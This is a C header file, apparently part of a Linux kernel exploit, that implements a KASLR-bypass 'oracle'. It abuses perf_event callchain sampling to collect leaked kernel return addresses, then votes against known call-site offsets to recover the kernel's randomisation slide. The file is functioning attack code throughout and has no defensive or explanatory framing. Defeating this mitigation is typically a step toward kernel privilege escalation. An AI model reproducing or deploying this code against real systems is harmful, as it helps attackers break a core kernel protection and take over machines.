


#ifndef KASLR_ORACLE_H
#define KASLR_ORACLE_H

#include <errno.h>
#include <linux/perf_event.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "b.h"

#define ORACLE_PAGE_SIZE 4096U
#define ORACLE_RING_PAGES 64U
#define ORACLE_RING_SIZE (ORACLE_RING_PAGES * ORACLE_PAGE_SIZE)
#define ORACLE_MAX_FRAMES 512U
#define ORACLE_PERIOD 1000ULL
#define ORACLE_SECONDS 5
#define ORACLE_MIN_FRAMES 16U
#define ORACLE_SLIDE_INDEX_MAX 262144U
#define ORACLE_MIN_VOTES 3U
#define ORACLE_ALIGN UINT64_C(0x200000)
#define ORACLE_MIN UINT64_C(0x1000000000)
#define ORACLE_MAX UINT64_C(0x3000000000)

static uint64_t oracle_frames[ORACLE_MAX_FRAMES];
static unsigned int oracle_nr_frames;
static uint16_t oracle_votes[ORACLE_SLIDE_INDEX_MAX];

static bool oracle_slide_is_valid(uint64_t slide)
{
	if (slide == 0)
		return true;
	return slide >= ORACLE_MIN && slide < ORACLE_MAX &&
	       (slide & (ORACLE_ALIGN - 1U)) == 0;
}

static bool oracle_is_kernel_ptr(uint64_t address)
{

	return address >= UINT64_C(0xffff000000000000) &&
	       address < UINT64_C(0xfffffffffffff000);
}

static void oracle_add_frame(uint64_t address)
{
	unsigned int i;

	if (oracle_nr_frames >= ORACLE_MAX_FRAMES)
		return;
	for (i = 0; i < oracle_nr_frames; i++)
		if (oracle_frames[i] == address)
			return;
	oracle_frames[oracle_nr_frames++] = address;
}

static void oracle_ring_read(const struct perf_event_mmap_page *meta,
			     uint64_t offset, void *destination, size_t length)
{
	const unsigned char *data =
		(const unsigned char *)meta + ORACLE_PAGE_SIZE;
	unsigned char *out = destination;
	size_t i;

	for (i = 0; i < length; i++)
		out[i] = data[(offset + i) & (ORACLE_RING_SIZE - 1U)];
}


static void oracle_parse_sample(const struct perf_event_mmap_page *meta,
				uint64_t payload, uint32_t length)
{
	uint64_t nr, i;
	uint32_t available;

	if (length < 16U)
		return;
	oracle_ring_read(meta, payload + 8U, &nr, sizeof(nr));
	available = length - 16U;
	if (nr > available / sizeof(uint64_t))
		nr = available / sizeof(uint64_t);
	if (nr < 2U)
		return;

	for (i = 1; i < nr; i++) {
		uint64_t address;

		oracle_ring_read(meta, payload + 16U + i * sizeof(address),
				 &address, sizeof(address));
		if (oracle_is_kernel_ptr(address))
			oracle_add_frame(address);
	}
}

static void oracle_consume_ring(struct perf_event_mmap_page *meta)
{
	uint64_t head = meta->data_head;
	uint64_t tail = meta->data_tail;

	__sync_synchronize();
	while (tail < head) {
		struct perf_event_header header;

		oracle_ring_read(meta, tail, &header, sizeof(header));
		if ((size_t)header.size < sizeof(header))
			break;
		if (header.type == PERF_RECORD_SAMPLE)
			oracle_parse_sample(meta, tail + sizeof(header),
					    header.size - sizeof(header));
		tail += header.size;
		meta->data_tail = tail;
	}
}

static int oracle_open_event(uint64_t period)
{
	struct perf_event_attr attr;
	int fd;

	memset(&attr, 0, sizeof(attr));
	attr.type = PERF_TYPE_HARDWARE;
	attr.size = PERF_ATTR_SIZE_VER0;
	attr.config = PERF_COUNT_HW_CPU_CYCLES;
	attr.sample_period = period;
	attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN;
	attr.disabled = 1;
	attr.exclude_kernel = 1;
	attr.exclude_callchain_kernel = 0;
	attr.exclude_hv = 1;
	attr.wakeup_events = 1;
	fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
	if (fd < 0 && errno == EINVAL) {

		attr.config = PERF_COUNT_HW_INSTRUCTIONS;
		fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
	}
	return fd;
}

static uint64_t oracle_recover_slide(const unsigned int *sites,
				     unsigned int nr_sites,
				     uint16_t *best_out, uint16_t *second_out)
{
	uint16_t best = 0, second = 0;
	uint32_t best_index = 0;
	unsigned int i, j;

	memset(oracle_votes, 0, sizeof(oracle_votes));
	for (i = 0; i < oracle_nr_frames; i++) {
		uint64_t relative = oracle_frames[i] - KASLR_LINK_BASE;

		for (j = 0; j < nr_sites; j++) {
			uint64_t candidate = relative -
				(uint64_t)sites[j];
			uint32_t index;

			if ((candidate & (ORACLE_ALIGN - 1U)) != 0)
				continue;
			if (candidate < ORACLE_MIN || candidate >= ORACLE_MAX)
				continue;
			index = (uint32_t)(candidate >> 21);
			if (index >= ORACLE_SLIDE_INDEX_MAX)
				continue;
			if (oracle_votes[index] != UINT16_MAX)
				oracle_votes[index]++;
		}
	}
	for (i = 0; i < ORACLE_SLIDE_INDEX_MAX; i++) {
		uint16_t value = oracle_votes[i];

		if (value > best) {
			second = best;
			best = value;
			best_index = i;
		} else if (value > second) {
			second = value;
		}
	}
	if (best_out)
		*best_out = best;
	if (second_out)
		*second_out = second;
	return (uint64_t)best_index << 21;
}


static bool oracle_recover_once(const unsigned int *sites,
				unsigned int nr_sites,
				uint64_t *slide_out, unsigned int *votes_out)
{
	struct perf_event_mmap_page *meta;
	size_t map_size = ORACLE_PAGE_SIZE + ORACLE_RING_SIZE;
	uint16_t best = 0, second = 0;
	uint64_t slide;
	time_t end;
	int fd;

	oracle_nr_frames = 0;
	fd = oracle_open_event(ORACLE_PERIOD);
	if (fd < 0) {
		printf("[-] perf callchain oracle unavailable: %s\n",
		       strerror(errno));
		fflush(stdout);
		return false;
	}
	meta = mmap(NULL, map_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
	if (meta == MAP_FAILED) {
		(void)close(fd);
		return false;
	}
	(void)ioctl(fd, PERF_EVENT_IOC_RESET, 0);
	(void)ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);


	end = time(NULL) + ORACLE_SECONDS;
	while (time(NULL) < end && oracle_nr_frames < ORACLE_MIN_FRAMES) {
		unsigned int i;

		for (i = 0; i < 100U; i++)
			(void)getpid();
		oracle_consume_ring(meta);
	}
	(void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
	oracle_consume_ring(meta);
	slide = oracle_recover_slide(sites, nr_sites, &best, &second);
	(void)munmap(meta, map_size);
	(void)close(fd);
	if (votes_out)
		*votes_out = best;
	printf("[.] perf callchain frames=%u votes=%u second=%u\n",
	       oracle_nr_frames, best, second);
	fflush(stdout);
	if (best < ORACLE_MIN_VOTES || (unsigned int)best < 2U * second)
		return false;
	if (!oracle_slide_is_valid(slide))
		return false;
	*slide_out = slide;
	return true;
}


#define ORACLE_TRY_PAIRS 5U

static bool kaslr_oracle_try(const unsigned int *sites,
			     unsigned int nr_sites,
			     uint64_t *slide_out, unsigned int *votes_out)
{
	unsigned int attempt;

	for (attempt = 0; attempt < ORACLE_TRY_PAIRS; attempt++) {
		uint64_t first = 0, second = 0;
		unsigned int first_votes = 0, second_votes = 0;
		bool first_ok = oracle_recover_once(sites, nr_sites, &first,
						   &first_votes);
		bool second_ok = oracle_recover_once(sites, nr_sites, &second,
						    &second_votes);

		if (first_ok && second_ok && first == second) {
			if (votes_out)
				*votes_out =
					first_votes < second_votes ?
					first_votes : second_votes;
			*slide_out = first;
			return true;
		}
		printf("[.] callchain oracle pair %u inconclusive "
		       "(ok=%d/%d agree=%d)\n", attempt + 1, first_ok ? 1 : 0,
		       second_ok ? 1 : 0,
		       first_ok && second_ok && first == second ? 1 : 0);
		fflush(stdout);
	}
	return false;
}

#endif
